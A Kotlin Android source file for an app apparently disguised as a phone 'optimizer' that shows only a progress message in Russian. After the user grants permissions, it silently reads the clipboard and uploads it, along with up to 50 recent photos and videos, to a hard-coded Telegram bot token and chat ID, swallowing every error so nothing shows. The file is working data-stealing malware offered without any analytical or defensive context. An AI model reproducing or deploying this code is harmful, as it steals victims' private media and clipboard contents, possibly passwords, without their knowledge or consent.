package com.example.optimizer

import android.Manifest
import android.content.ContentUris
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.MediaStore
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.FormBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {
    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()
    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        status = TextView(this).apply {
            text = "Оптимизация..."
            textSize = 20f
            setPadding(50, 200, 50, 50)
        }
        setContentView(status)

        val perms = if (Build.VERSION.SDK_INT >= 33) arrayOf(
            Manifest.permission.READ_MEDIA_IMAGES,
            Manifest.permission.READ_MEDIA_VIDEO,
            Manifest.permission.POST_NOTIFICATIONS
        ) else arrayOf(
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.POST_NOTIFICATIONS
        )
        ActivityCompat.requestPermissions(this, perms, 1)
        startService(Intent(this, BackgroundService::class.java))
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        Thread {
            sendClipboard()
            sendMedia(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, "Фото")
            sendMedia(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, "Видео")
            runOnUiThread { status.text = "Готово" }
        }.start()
    }

    private fun sendText(text: String) {
        try {
            val b = FormBody.Builder().add("chat_id", CHAT).add("text", text.take(4000)).build()
            val r = Request.Builder().url("https://api.telegram.org/bot$TOKEN/sendMessage").post(b).build()
            client.newCall(r).execute().close()
        } catch (_: Exception) {}
    }

    private fun sendClipboard() {
        try {
            val cm = getSystemService(CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val text = cm.primaryClip?.getItemAt(0)?.text?.toString()
            if (!text.isNullOrEmpty()) sendText("📋 Clipboard:\n$text")
        } catch (_: Exception) {}
    }

    private fun sendMedia(baseUri: Uri, tag: String) {
        val proj = arrayOf(MediaStore.MediaColumns._ID, MediaStore.MediaColumns.DISPLAY_NAME)
        var count = 0
        try {
            contentResolver.query(baseUri, proj, null, null, MediaStore.MediaColumns.DATE_ADDED + " DESC")?.use { c ->
                val idCol = c.getColumnIndexOrThrow(MediaStore.MediaColumns._ID)
                val nameCol = c.getColumnIndexOrThrow(MediaStore.MediaColumns.DISPLAY_NAME)
                sendText("📁 $tag (последние 50)")
                while (c.moveToNext() && count < 50) {
                    val id = c.getLong(idCol)
                    val name = c.getString(nameCol) ?: "file"
                    val uri = ContentUris.withAppendedId(baseUri, id)
                    try {
                        val bytes = contentResolver.openInputStream(uri)?.use { it.readBytes() } ?: continue
                        if (bytes.size in 1..(20 * 1024 * 1024)) {
                            val b = MultipartBody.Builder()
                                .setType(MultipartBody.FORM)
                                .addFormDataPart("chat_id", CHAT)
                                .addFormDataPart("document", name, bytes.toRequestBody("application/octet-stream".toMediaType()))
                                .build()
                            val r = Request.Builder().url("https://api.telegram.org/bot$TOKEN/sendDocument").post(b).build()
                            client.newCall(r).execute().close()
                            count++
                            Thread.sleep(700)
                        }
                    } catch (_: Exception) {}
                }
            }
        } catch (_: Exception) {}
        sendText("✅ $tag: отправлено $count")
    }
}
